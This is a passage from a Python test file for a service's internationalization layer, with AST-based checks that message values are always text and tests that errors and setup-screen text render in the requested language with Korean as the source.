                   ("planner.py", "plan.scope.identity_measured", "far"), ("planner.py", "plan.scope.identity_measured", "frr")}
        bad, seen = [], 0
        for f in files:
            b, n = _value_problems(f.read_text(encoding="utf-8"), f.name, allowed)
            bad, seen = bad + b, seen + n
        self.assertGreater(seen, 120)
        self.assertEqual(bad, [])
        self.assertEqual(i18n.Msg("improve.unknown_option", option_id=str(None)).text("ko"), KO["ShippedCatalogs.test_values_are_given_as_text.1"])   # same text as in the original code
        # does this check actually catch them — checked directly on small snippets, not relying on how much code is scanned (an id picked from two · an assembled id · a call under another name · values passed with **)
        caught = {KO["ShippedCatalogs.test_values_are_given_as_text.2"]: 'i18n.Msg("a.b" if x else "a.c", v=d.get("k"))', KO["ShippedCatalogs.test_values_are_given_as_text.3"]: 'i18n.t(f"a.{k}", v=n)', KO["ShippedCatalogs.test_values_are_given_as_text.4"]: 'M("a.b", v=n)', KO["ShippedCatalogs.test_values_are_given_as_text.5"]: 'Msg("a.b", v=None)',
                  KO["ShippedCatalogs.test_values_are_given_as_text.6"]: 'tasks.i18n.t("a.b", v=x.y)', KO["ShippedCatalogs.test_values_are_given_as_text.7"]: 'i18n.Msg("a.b", **kw)', KO["ShippedCatalogs.test_values_are_given_as_text.8"]: '_i18n.t("a.b", v=n)', KO["ShippedCatalogs.test_values_are_given_as_text.9"]: 'i18n.t("a.b", v=str(x) if x else y)',
                  KO["ShippedCatalogs.test_values_are_given_as_text.10"]: 'i18n.t("ok.id" if x else "other.id", reason=why)'}
        for what, line in caught.items():
            self.assertEqual(len(_value_problems(line, "x.py", {("x.py", "ok.id", "reason")})[0]), 1, what)
        passed = ['i18n.Msg("a.b" if x else "a.c", v=str(n), w=f"{n}", z=", ".join(p), q=type(e).__name__, r=i18n.Msg("c.d"), s=a or "x", u=str(a)[:3], y="a" + str(b))',
                  'i18n.t("ok.id", reason=why, lang=lg, default=old)', 'i18n.t("ok.id" if x else "ok.id", reason=why)', 'other.t("a.b", v=n)', 'i18n.catalog("ko", v=n)']
        for line in passed:
            self.assertEqual(_value_problems(line, "x.py", {("x.py", "ok.id", "reason")})[0], [], line)
        # the naming convention (…_msg() · …_m) is trusted only in service.py — in other files (server.py's _search_msg is always None, _m is a dict) such names are not accepted as values. sentences may be None
        for line, where, n in (('i18n.Msg("a.b", v=_x_msg())', "server.py", 1), ('i18n.Msg("a.b", v=foo_m)', "server.py", 1), ('i18n.Msg("a.b", v=_x_msg(), w=foo_m)', "service.py", 0),
                               ('i18n.Msg("a.b", v=i18n.sentences(a, b))', "service.py", 1)):
            self.assertEqual(len(_value_problems(line, where)[0]), n, (line, where))
        self.assertEqual(_name_promise_problems((here / "service.py").read_text(encoding="utf-8"), "service.py"), [])
        broken = ["x_m = None", "x_m = a if c else None", "x_m = None if c else a", "x_m = i18n.sentences(a, b)", "x_m = i18n.stored(m)", "x_m = i18n.msg_of(e)",
                  "x_m = i18n.render(m)", "x_m = i18n.kept(r, 'a')", "x_m = _i18n.sentences(a)", "x_m = a and i18n.Msg('a.b')", "x_m = a or None", "x_m = 5 or a",
                  "x_m = {}", "x_m = {a}", "x_m = [a for a in b]", "x_m = (a, b)", "x_m = [i18n.Msg('a.b')]", "x_m = 3", "x_m: str = None", "x_m, y = None, b", "x_m += None",
                  "x_m = lambda: 'a'", "x_m = d.get('k')", "x_m = d.get('k', None)", "x_m = next(it, None)", "x_m = getattr(o, 'n', None)",
                  "(x_m := d.get('k'))", "[x_m, y] = None, 1", "(x_m, y), z = (None, 1), 2", "x_m, *rest = None, 1, 2", "x_m, y = f()",
                  "for x_m in (None,):\n    pass", "[1 for x_m in xs]", "with nullcontext(None) as x_m:\n    pass", "def f(x_m=None):\n    return 1",
                  "def f(*, x_m=None):\n    return 1", "def f(x_m=None, /):\n    return 1", "from os.path import dirname as y_msg", "import tasks.i18n as y_msg",
                  "y_msg = lambda c: None", "y_msg = f", "x_m = (y := None)", "[y_msg, z] = f, g", "async def f():\n    async for x_m in xs:\n        pass",
                  "for y_msg in fs:\n    pass", "with f() as y_msg:\n    pass", "x_m = d.pop('k', None)", "x_m = d.setdefault('k')",
                  "def y_msg():\n    return None", "def y_msg():\n    if a:\n        return\n    return 'x'", "def y_msg():\n    pass",
                  "def y_msg(c):\n    if c:\n        return 'x'", "def y_msg():\n    return {'a': 1}", "def y_msg():\n    return i18n.stored(a)",
                  "def y_msg(c):\n    return T.get(c)", "def y_msg(c):\n    try:\n        return f(c)\n    except KeyError:\n        pass",
                  "def y_msg(c):\n    try:\n        x = f(c)\n    except KeyError:\n        return 'b'", "def y_msg(c):\n    with c:\n        x = 1",
                  "def y_msg(c):\n    with contextlib.suppress(KeyError):\n        return T[c]", "def y_msg(xs):\n    for x in xs:\n        return x",
                  "class A:\n    def f(self):\n        x_m = None", "class A:\n    def _y_msg(self):\n        return None",
                  "def f():\n    def y_msg():\n        return None\n    return y_msg", "def f():\n    x_m = None\n    return x_m"]
        for src in broken:
            self.assertEqual(len(_name_promise_problems(src, "service.py")), 1, src)
        for src in ("x_m = i18n.Msg('a.b')", "x_m = '' if c else i18n.Msg('a.b')", "x_m = a or ''", "x_m = None or a", "x_m = i18n.joined(p, ', ')", "x_m = i18n.forms(a, b)",
                    "x_m = i18n.clip(m, 3)", "x_m = i18n.t('a.b')", "x_m = f'{a}'", "x_m = d.get('k', '')", "x_m = next(it, '')", "x_m = getattr(o, 'n', '')",
                    "def y_msg():\n    def inner():\n        return None\n    return 'x'",
                    "def y_msg():\n    if a:\n        return 'a'\n    raise ValueError(a)", "def y_msg(c):\n    if c:\n        return 'a'\n    else:\n        return 'b'",
                    "def y_msg(c):\n    try:\n        return f(c)\n    except KeyError:\n        return 'b'", "def y_msg(c):\n    with c:\n        return 'a'",
                    "def y_msg(c):\n    try:\n        x = f(c)\n    except KeyError:\n        return 'b'\n    else:\n        return x",
                    "def f(x_m=''):\n    return 1", "y = None", "x_m, y = i18n.Msg('a.b'), None", "for kv in xs:\n    pass", "x_m = d.pop('k')",
                    "x_m = d.setdefault('k', '')", "d[k_m], y = f()", "import tasks.morph_msg", "def y_msg(c):\n    with suppress_log():\n        return 'a'"):
            self.assertEqual(_name_promise_problems(src, "service.py"), [], src)
        # does it catch them in the real file too — a copy with None planted in a …_m inside a method and in a function nested in a method (…_msg)
        real = (here / "service.py").read_text(encoding="utf-8")
        planted = real.replace('        tl = (extra or {}).get("timeline") or {}\n', '        tl = (extra or {}).get("timeline") or {}\n        planted_m = None\n', 1)
        planted = planted.replace("        def shown_msg(ts):\n", "        def shown_msg(ts):\n            if not ts:\n                return None\n", 1)
        self.assertNotEqual(planted, real)
        found = _name_promise_problems(planted, "service.py")
        self.assertEqual(len(found), 2, found)
        self.assertTrue(any("planted_m = None" in x for x in found) and any("shown_msg: return None" in x for x in found), found)

    def test_no_message_uses_a_place_name_the_mechanism_reserves(self):
        for lang in i18n.LANGS:
            for k, v in i18n.catalog(lang)["messages"].items():
                self.assertNotIn("default", i18n._PLACE.findall(v), (lang, k))             # Msg(..., default=) is the argument that takes the original sentence


class ErrorsCarryMessageIds(unittest.TestCase):
    def test_errors_render_in_the_requested_language(self):
        from tasks.service import ServiceError
        from tasks.sessions import SessionError
        e = SessionError("session_not_found", i18n.Msg("session.not_found", session_id="sess_x"), 404)
        self.assertEqual((e.message, str(e)), (KO["ErrorsCarryMessageIds.test_errors_render_in_the_requested_language.1"], KO["ErrorsCarryMessageIds.test_errors_render_in_the_requested_language.2"]))     # logs and tests see the source text (Korean)
        s = ServiceError(e.code, e.msg or e.message, e.status)
        self.assertEqual(s.message, KO["ErrorsCarryMessageIds.test_errors_render_in_the_requested_language.3"])
        self.assertIn("sess_x", s.text("en"))
        self.assertNotEqual(s.text("en"), s.message)
        tok = i18n.use("ja")
        try:
            self.assertEqual(s.body()["message"], s.text("ja"))
            self.assertNotEqual(s.body()["message"], s.message)
        finally:
            i18n.reset(tok)
        self.assertEqual(s.body()["message"], s.message)                                    # Korean when no request language is set
        plain = ServiceError("x", KO["ErrorsCarryMessageIds.test_errors_render_in_the_requested_language.4"], 400)                                   # an error without a message id stays as is, whatever the request language
        self.assertEqual((plain.text("ja"), plain.msg), (KO["ErrorsCarryMessageIds.test_errors_render_in_the_requested_language.5"], None))


HANGUL = __import__("re").compile(KO["<module>.1"])
PINNED_KO = (3172, "2e8811a01d5bdfa778b8cd553d6a861e15717836dbf96eaa59345aa9914b38f0")   # The whole Korean source text (number of ids, fingerprint) — each time sentences get message ids, compare with the original text, then update. Texts changed on purpose: check that the fingerprint of the rest is unchanged, then update.


def _strings(o, path=""):
    if isinstance(o, dict):
        for k, v in o.items():
            yield from _strings(v, f"{path}.{k}")
    elif isinstance(o, list):
        for i, v in enumerate(o):
            yield from _strings(v, f"{path}[{i}]")
    elif isinstance(o, str):
        yield path, o


def _code_files(skip=()) -> list:
    """Every server code file that may use sentence ids: deploy/pc_tools/**/*.py except tests, the checks/ tools and say.py (it takes the id
    from its command line), plus ops_web/server.py and review_api.py. skip: file names to leave out."""
    pc = Path(i18n.__file__).resolve().parents[1]
    files = [f for f in sorted(pc.rglob("*.py")) if not f.name.startswith("test_") and f.name != "say.py" and f.name not in skip
             and not {"checks", "__pycache__"} & set(f.relative_to(pc).parts)]
    return files + [pc.parent / "ops_web" / "server.py", pc.parent / "ops_web" / "review_api.py"]


def _value_problems(src: str, name: str, allowed=frozenset()) -> tuple:
    """Find the values of message-id calls (i18n.t · i18n.Msg · M · Msg) that are not text → ([problems], number of values seen). Calls are recognized with the same naming rule as the id test.
    Checks every value of a call whose id is a string constant · one of two (if/else) · assembled (f-string) (an unreadable id is recorded as a failure by the id test).
    allowed: (file, id, value name) — places that pass on a message (Msg). When there are two ids, both must be allowed. Values passed with ** cannot be read and are recorded as problems."""
    import ast

    def is_msg(n):
        if not isinstance(n, ast.Call):
            return False
        fn = n.func
        full = fn.id if isinstance(fn, ast.Name) else f"{ast.unparse(fn.value)}.{fn.attr}" if isinstance(fn, ast.Attribute) else ""
        base, _, attr = full.rpartition(".")
        return full in ("M", "Msg") or (attr in ("t", "Msg") and "i18n" in base.lower())

    def text(v):
        if isinstance(v, ast.Constant):
            return isinstance(v.value, str)
        if isinstance(v, ast.JoinedStr) or is_msg(v):
            return True
        if isinstance(v, ast.Call) and isinstance(v.func, ast.Name) and v.func.id == "str":
            return True
        if isinstance(v, ast.Call) and isinstance(v.func, ast.Attribute) and v.func.attr == "join" and isinstance(v.func.value, ast.Constant):
            return True
        if isinstance(v, ast.Attribute) and v.attr == "__name__":
            return True
        if isinstance(v, ast.Call) and isinstance(v.func, ast.Name) and v.func.id in ("repr", "len") and len(v.args) == 1 and not v.keywords:
            return True                                                                      # repr() is always text and len() always a number: neither can be None
        if isinstance(v, ast.Call) and isinstance(v.func, ast.Attribute) and v.func.attr in ("clip", "joined", "forms") and "i18n" in ast.unparse(v.func.value).lower():
            return True                                                                      # clipped · joined · per-language-form messages (i18n.clip · joined · forms) — always text or a message (sentences may be None)
        if name == "service.py" and isinstance(v, ast.Call) and isinstance(v.func, ast.Name) and v.func.id.endswith("_msg"):
            return True                                                                      # naming convention (service.py only): …_msg() returns a message (Msg) or text — enforced by _name_promise_problems
        if name == "service.py" and isinstance(v, ast.Name) and v.id.endswith("_m"):
            return True                                                                      # naming convention (service.py only): a …_m variable is a message (Msg) or text (never None — "" when empty)
        if isinstance(v, ast.Subscript) and isinstance(v.slice, ast.Slice):
            return text(v.value)
        if isinstance(v, ast.IfExp):
            return text(v.body) and text(v.orelse)
        if isinstance(v, ast.BoolOp) and isinstance(v.op, ast.Or):
            return text(v.values[-1])                                                        # x or <text>: when x is empty, the last one is used
        if isinstance(v, ast.BinOp) and isinstance(v.op, ast.Add):
            return text(v.left) and text(v.right)                                            # text + text
        return False
    bad, seen = [], 0
    for n in ast.walk(ast.parse(src)):
        if not (is_msg(n) and n.args):
            continue
        first = n.args[0]
        if isinstance(first, ast.Constant) and isinstance(first.value, str):
            ids = [first.value]
        elif isinstance(first, ast.IfExp) and all(isinstance(x, ast.Constant) and isinstance(x.value, str) for x in (first.body, first.orelse)):
            ids = [first.body.value, first.orelse.value]                                     # an id that picks one of two — the values are checked the same way
        elif isinstance(first, ast.JoinedStr):
            ids = [ast.unparse(first)]                                                       # an assembled id — the values are checked (the id prefix is checked by the id test)
        else:
            continue
        for k in n.keywords:
            seen += 1
            if k.arg is None:
                bad.append(f"{name}:{n.lineno} {'|'.join(ids)} **{ast.unparse(k.value)}")
            elif k.arg not in ("default", "lang") and not text(k.value) and not all((name, mid, k.arg) in allowed for mid in ids):
                bad.append(f"{name}:{n.lineno} {'|'.join(ids)} {k.arg}={ast.unparse(k.value)}")
    return bad, seen


def _name_promise_problems(src: str, name: str) -> list:
    """Does service.py keep the naming convention the value guard trusts there — no value that may not be a message · text goes into a …_m variable, and a …_msg function (module-level · nested · method)
    never returns such a value and always returns once it reaches the end.
    - …_m is set only by `name = value` (or between tuples of the same length) — loops · comprehensions · with · := · unpacking (lists · * · nested tuples · function results) cannot be seen by the guard, so they fail.
      Parameter defaults are checked too. A …_msg name is made only with def (lambda · assignment · import alias fail).
    - 'value that may not be' = None · a non-string constant · collections (list · dict · tuple · set · comprehension) · lambda · a conditional expression with such a branch · `x and y` · `x or y` whose last operand is such ·
      an i18n function other than the ones that always give text (Msg · t · joined · forms · clip · source_text · text_of) (sentences · stored · msg_of · render · kept … — may be None) ·
      `.get(…)` · `next(…, default)` · `getattr(…, …, default)` with no default or with such a default.
    - 'always returns once it reaches the end' = the last statement is return · raise, or an if/else · try (both the body and the handlers) · with (other than suppress) that ends that way.
    Only obvious forms are checked (values returned by other functions · received as parameters are not seen) — the actual values are checked by the result-summary comparison (synthetic input) and the tests."""
    import ast
    always_text = {"Msg", "t", "joined", "forms", "clip", "source_text", "text_of"}
    containers = (ast.Dict, ast.List, ast.Set, ast.Tuple, ast.DictComp, ast.ListComp, ast.SetComp, ast.GeneratorExp, ast.Lambda)

    def literal_non_text(v):
        return isinstance(v, containers) or (isinstance(v, ast.Constant) and not isinstance(v.value, str))

    def not_text(v):
        if v is None or literal_non_text(v):
            return True
        if isinstance(v, ast.IfExp):
            return not_text(v.body) or not_text(v.orelse)
        if isinstance(v, ast.BoolOp):                                                        # x and y can be x · x or y is the first truthy value or the last value
            return isinstance(v.op, ast.And) or not_text(v.values[-1]) or any(literal_non_text(x) and not (isinstance(x, ast.Constant) and not x.value)
                                                                              for x in v.values[:-1])
        if isinstance(v, ast.NamedExpr):
            return not_text(v.value)
        if isinstance(v, ast.Call):
            fn = v.func
            if isinstance(fn, ast.Attribute) and "i18n" in ast.unparse(fn.value).lower():
                return fn.attr not in always_text
            if isinstance(fn, ast.Attribute) and fn.attr in ("get", "setdefault"):           # d.get(k) · d.get(k, None) · d.setdefault(k)
                return len(v.args) < 2 or not_text(v.args[1])
            if isinstance(fn, ast.Attribute) and fn.attr == "pop" and len(v.args) >= 2:      # d.pop(k, None) — without a default, a missing key raises (not None)
                return not_text(v.args[1])
            if isinstance(fn, ast.Name) and fn.id == "next" and len(v.args) == 2:
                return not_text(v.args[1])
            if isinstance(fn, ast.Name) and fn.id == "getattr" and len(v.args) == 3:
                return not_text(v.args[2])
        return False

    def always_returns(body):
        last = body[-1] if body else None
        if isinstance(last, (ast.Return, ast.Raise)):
            return True
        if isinstance(last, ast.If):
            return always_returns(last.body) and always_returns(last.orelse)
        if isinstance(last, (ast.With, ast.AsyncWith)):                                     # suppress(…) swallows the exception and just falls through
            return always_returns(last.body) and not any(isinstance(it.context_expr, ast.Call) and (getattr(it.context_expr.func, "id", None) == "suppress"
                                                                                                or getattr(it.context_expr.func, "attr", None) == "suppress")
                                                         for it in last.items)
        if isinstance(last, ast.Try):
            return always_returns(last.finalbody) or ((always_returns(last.body) or always_returns(last.orelse)) and all(always_returns(h.body) for h in last.handlers))
        return False

    def names(t):
        return [x.id for x in ast.walk(t) if isinstance(x, ast.Name) and isinstance(x.ctx, ast.Store)]          # only names being bound (not the k_m in d[k_m])

    bad = []
    for n in ast.walk(ast.parse(src)):
        if isinstance(n, (ast.Assign, ast.AnnAssign, ast.AugAssign)):
            pairs, hidden = [], []
            for t in (n.targets if isinstance(n, ast.Assign) else [n.target]):
                if isinstance(t, ast.Name):
                    pairs.append((t.id, n.value))
                elif isinstance(t, ast.Tuple) and isinstance(n.value, ast.Tuple) and len(t.elts) == len(n.value.elts) and all(isinstance(e, (ast.Name, ast.Attribute, ast.Subscript)) for e in t.elts):
                    pairs += [(e.id, v) for e, v in zip(t.elts, n.value.elts) if isinstance(e, ast.Name)]
                else:
                    hidden += names(t) if isinstance(t, (ast.Tuple, ast.List)) else []
            if any(x.endswith("_msg") for x, _ in pairs) or any(x.endswith("_msg") for x in hidden):
                bad.append(f"{name}:{n.lineno}{KO['_name_promise_problems.1']}{ast.unparse(n)[:120]}")
            elif any(x.endswith("_m") and not_text(v) for x, v in pairs) or any(x.endswith("_m") for x in hidden):
                bad.append(f"{name}:{n.lineno} {ast.unparse(n)[:120]}")
        elif isinstance(n, (ast.For, ast.AsyncFor, ast.comprehension, ast.NamedExpr)) and any(x.endswith(("_m", "_msg")) for x in names(n.target)):
            bad.append(f"{name}:{getattr(n, 'lineno', getattr(n.target, 'lineno', 0))}{KO['_name_promise_problems.2']}{ast.unparse(n.target)[:80]}")
        elif isinstance(n, (ast.With, ast.AsyncWith)) and any(x.endswith(("_m", "_msg")) for it in n.items if it.optional_vars is not None for x in names(it.optional_vars)):
            bad.append(f"{name}:{n.lineno}{KO['_name_promise_problems.3']}")
        elif isinstance(n, (ast.Import, ast.ImportFrom)) and any((a.asname or (a.name.split(".")[0] if isinstance(n, ast.Import) else a.name)).endswith("_msg") for a in n.names):
            bad.append(f"{name}:{n.lineno}{KO['_name_promise_problems.4']}{ast.unparse(n)[:120]}")
        elif isinstance(n, ast.arguments):
            pos = n.posonlyargs + n.args
            for a, d in list(zip(pos[len(pos) - len(n.defaults):], n.defaults)) + [(a, d) for a, d in zip(n.kwonlyargs, n.kw_defaults) if d is not None]:
                if a.arg.endswith("_m") and not_text(d):
                    bad.append(f"{name}:{d.lineno}{KO['_name_promise_problems.5']}{a.arg}{KO['_name_promise_problems.6']}{ast.unparse(d)[:60]}")
        if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef)) and n.name.endswith("_msg"):
            stack = list(n.body)
            while stack:                                                                     # a return in a nested function · lambda · class belongs to that one (checked separately)
                x = stack.pop()
                if isinstance(x, ast.Return) and not_text(x.value):
                    bad.append(f"{name}:{x.lineno} {n.name}: {ast.unparse(x)[:120]}")
                if not isinstance(x, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda, ast.ClassDef)):
                    stack.extend(ast.iter_child_nodes(x))
            if not always_returns(n.body):
                bad.append(f"{name}:{n.lineno} {n.name}{KO['_name_promise_problems.7']}")
    return bad


class SentencesInsideSentences(unittest.TestCase):
    """A message nested in a message is rendered in the same language as the outer message. Also after it is stored and read back."""

    def test_a_message_given_as_a_value_follows_the_outer_language(self):
        why = i18n.Msg("session.capture.no_xcb")
        m = i18n.Msg("session.capture_backend_not_supported", reason=why)
        self.assertEqual(m.text("ko"), KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.1"])
        self.assertFalse(HANGUL.search(m.text("en")), m.text("en"))                          # no Korean is appended to the end of an English sentence
        self.assertIn("session.capture_backend_not_supported", i18n.catalog("ja")["messages"])
        self.assertNotIn("session.capture.no_xcb", i18n.catalog("ja")["messages"])
        self.assertEqual(m.text("ja"), m.text("en"))                                         # if the inner message is missing in that language, the whole message falls back to the next language (so two languages never mix in one sentence)
        legacy = i18n.Msg("session.capture_backend_not_supported", reason=i18n.Msg("x.not_in_any_catalog", KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.2"]))
        self.assertTrue(legacy.text("en").startswith("This server cannot capture the screen itself: "))   # if the inner one is in no language, the outer one uses the requested language and the inner one its own text
        self.assertTrue(legacy.text("en").endswith(KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.3"]))
        stored = json.loads(json.dumps(m.as_dict()))                                         # nested messages are stored as JSON too
        self.assertEqual(stored, {"id": "session.capture_backend_not_supported", "params": {"reason": {"$msg": {"id": "session.capture.no_xcb"}}}})
        self.assertEqual((i18n.render(stored, "en"), i18n.render(stored, "ko")), (m.text("en"), m.text("ko")))
        self.assertEqual(i18n.Msg.from_dict(stored).as_dict(), stored)
        self.assertIsNone(i18n.Msg.from_dict(KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.4"]))
        self.assertEqual(i18n.render(KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.5"], "en", default=KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.6"]), KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.7"])                # old records (text only) stay as is
        gone = {"id": "x.renamed_later", "params": {"a": "X"}}                               # a record whose id has since disappeared — the text kept with it is used as is (not re-filled)
        self.assertIsNone(i18n.stored(gone))
        self.assertEqual(i18n.render(gone, "en", default=KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.8"]), KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.9"])
        kept = i18n.Msg("x.not_in_catalog_yet", KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.10"], item="open_detector")
        again = i18n.stored(json.loads(json.dumps(kept.as_dict())))                          # if it carries the original sentence, it still renders after being stored and read back
        self.assertEqual((again.text("en"), kept.as_dict()["default"]), (KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.11"], KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.12"]))
        outer = i18n.Msg("session.capture_backend_not_supported", reason=kept)
        self.assertTrue(i18n.render(json.loads(json.dumps(outer.as_dict())), "ko").endswith(KO["SentencesInsideSentences.test_a_message_given_as_a_value_follows_the_outer_language.13"]))
        broken = {"id": "session.capture_backend_not_supported", "params": {"reason": {"$msg": 5}}}
        self.assertTrue(i18n.render(broken, "ko").endswith(": {reason}"))                    # an unreadable value is not hidden as a blank

    def test_value_names_are_free_and_odd_values_are_stored_as_text(self):
        m = i18n.Msg("x.no_such_id", KO["SentencesInsideSentences.test_value_names_are_free_and_odd_values_are_stored_as_text.1"], lang="ko", msg_id="a.b", n=3)
        self.assertEqual(m.text("en"), KO["SentencesInsideSentences.test_value_names_are_free_and_odd_values_are_stored_as_text.2"])                                        # lang · msg_id can also be used as value names
        self.assertEqual(i18n.Msg("x.no_such_id", "{p}", p=Path("a/b")).as_dict()["params"], {"p": "a/b"})
        self.assertEqual(i18n.split(KO["SentencesInsideSentences.test_value_names_are_free_and_odd_values_are_stored_as_text.3"]), (None, KO["SentencesInsideSentences.test_value_names_are_free_and_odd_values_are_stored_as_text.4"]))
        got = i18n.split(i18n.Msg("session.not_found", session_id="s1"))
        self.assertEqual((got[0].id, got[1]), ("session.not_found", KO["SentencesInsideSentences.test_value_names_are_free_and_odd_values_are_stored_as_text.5"]))


class EveryErrorClassCarriesMessageIds(unittest.TestCase):
    def test_engine_errors_keep_the_id_through_to_the_response(self):
        from tasks import assistant_chat, confirm, identity, improve, model_library, model_sources, quick_answer, setup
        from tasks.service import ServiceError
        classes = [model_library.LibraryError, model_sources.SourceError, setup.SetupError, quick_answer.QuickError, identity.IdentityError,
                   improve.ImproveError, confirm.ConfirmError, assistant_chat.AssistantError]
        for cls in classes:
            e = cls("some_code", i18n.Msg("session.not_found", session_id="s1"), 404)
            self.assertEqual((e.code, e.status, e.message, str(e), e.msg.id), ("some_code", 404, KO["EveryErrorClassCarriesMessageIds.test_engine_errors_keep_the_id_through_to_the_response.1"], KO["EveryErrorClassCarriesMessageIds.test_engine_errors_keep_the_id_through_to_the_response.2"], "session.not_found"), cls.__name__)
            s = ServiceError(e.code, e.msg or e.message, e.status, details=e.details)
            self.assertFalse(HANGUL.search(s.text("en")), cls.__name__)
            plain = cls("some_code", KO["EveryErrorClassCarriesMessageIds.test_engine_errors_keep_the_id_through_to_the_response.3"])
            self.assertEqual((plain.message, plain.msg), (KO["EveryErrorClassCarriesMessageIds.test_engine_errors_keep_the_id_through_to_the_response.4"], None), cls.__name__)

    def test_the_service_passes_the_id_on_instead_of_the_korean_text(self):
        from tasks import model_library
        from tasks.service import ServiceError, TaskService
        svc = TaskService(root=Path(tempfile.mkdtemp(prefix="i18n_svc_")), server_instance_id="srv_i18n")

        def boom():
            raise model_library.LibraryError("model_not_found", i18n.Msg("session.not_found", session_id="s9"), 404)
        with self.assertRaises(ServiceError) as cm:
            svc._lib(boom)
        self.assertEqual((cm.exception.code, cm.exception.message), ("model_not_found", KO["EveryErrorClassCarriesMessageIds.test_the_service_passes_the_id_on_instead_of_the_korean_text.1"]))
        self.assertFalse(HANGUL.search(cm.exception.text("en")))

    def test_a_failed_command_answers_again_in_the_language_of_whoever_asks(self):
        from tasks.service import ServiceError, TaskService
        svc = TaskService(root=Path(tempfile.mkdtemp(prefix="i18n_cmd_")), server_instance_id="srv_i18n")

        def fail():
            raise ServiceError("session_not_found", i18n.Msg("session.not_found", session_id="s7"), 404, details={"a": 1})
        body = {"command_id": "cmd_i18n_0001"}
        tok = i18n.use("en")                                                                 # even if the failed request was in English, the text kept in the record is the source text (Korean)
        try:
            with self.assertRaises(ServiceError):
                svc._command("test.kind", body, fail)
        finally:
            i18n.reset(tok)
        rec = svc.store.get_command("cmd_i18n_0001")
        self.assertEqual((rec["error"]["message"], rec["error_msg"]["id"]), (KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.1"], "session.not_found"))      # the record keeps both the source text and the id
        self.assertEqual(sorted(rec["error"]), ["code", "details", "message", "status"])                                    # the id goes in a field next to error — error keeps its old shape
        ko = svc.get_command("cmd_i18n_0001")["command"]
        self.assertEqual((ko["error"], "error_msg" in ko), (rec["error"], False))                                           # the id is not sent out
        tok = i18n.use("en")
        try:
            en = svc.get_command("cmd_i18n_0001")["command"]["error"]["message"]
            with self.assertRaises(ServiceError) as cm:                                      # resending with the same command id gives the same failure — in this request's language
                svc._command("test.kind", body, fail)
            again = cm.exception.body()["message"]
        finally:
            i18n.reset(tok)
        self.assertIn("s7", en)
        self.assertFalse(HANGUL.search(en), en)
        self.assertEqual(again, en)
        self.assertEqual(cm.exception.message, KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.2"])
        self.assertEqual(svc._stored_error({"code": "x", "message": KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.3"], "status": 409})["message"], KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.4"])   # an old record without an id: text as is
        stale = {**rec, "error": {**rec["error"], "message": KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.5"]}, "error_msg": {"id": "x.renamed_later", "params": {"b": "X"}}}
        svc.store.put_command("cmd_i18n_0001", stale)                                        # the id has since disappeared — lookup and resend give the same text (the kept text)
        self.assertEqual(svc.get_command("cmd_i18n_0001")["command"]["error"]["message"], KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.6"])
        with self.assertRaises(ServiceError) as cm2:
            svc._command("test.kind", body, fail)
        self.assertEqual((cm2.exception.message, cm2.exception.body()["message"]), (KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.7"], KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.8"]))
        inner = {**stale, "error_msg": {"id": "session.capture_backend_not_supported", "params": {"reason": {"$msg": {"id": "session.capture.renamed_later"}}}}}
        svc.store.put_command("cmd_i18n_0001", inner)                                        # the outer id exists but the nested message's id has disappeared — again the kept text
        self.assertEqual(svc.get_command("cmd_i18n_0001")["command"]["error"]["message"], KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.9"])
        elsewhere = i18n.Msg("x.only_in_another_translation")
        self.assertFalse(elsewhere.known())
        self.assertEqual(svc._stored_error(KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.10"], {"id": "session.not_found"}), KO["EveryErrorClassCarriesMessageIds.test_a_failed_command_answers_again_in_the_language_of_whoever_asks.11"])   # does not crash on a corrupt record


class PreparationScreen(unittest.TestCase):
    """The setup screen's (GET /api/v1/setup) names · purposes · guidance go out in the requested language — the Korean is identical, character for character, to the original text."""

    def status(self, lang=None, **kw):
        from tasks import setup
        if lang is None:
            return setup.status(**kw)
        tok = i18n.use(lang)
        try:
            return setup.status(**kw)
        finally:
            i18n.reset(tok)

    def test_every_item_has_its_sentences_in_korean_and_english(self):
        ko, en = (i18n.catalog(lg)["messages"] for lg in ("ko", "en"))
        st = self.status(interpretation={"available": {"local": True}})
        self.assertEqual([i["id"] for i in st["items"]][:2], ["runtime", "detector"])
        for it in st["items"]:
            for part in ("title", "needed_for"):
                mid = f"setup.item.{it['id']}.{part}"
                self.assertIn(mid, ko)
                self.assertIn(mid, en)
                self.assertEqual(it[part], ko[mid])                                          # Korean source text when no request language is set
        self.assertEqual(st["items"][0]["title"], KO["PreparationScreen.test_every_item_has_its_sentences_in_korean_and_english.1"])
        self.assertEqual(st["note"], ko["setup.note"])
        self.assertEqual(st["items"][-1]["note"], KO["PreparationScreen.test_every_item_has_its_sentences_in_korean_and_english.2"])

    def test_korean_source_text_is_pinned(self):
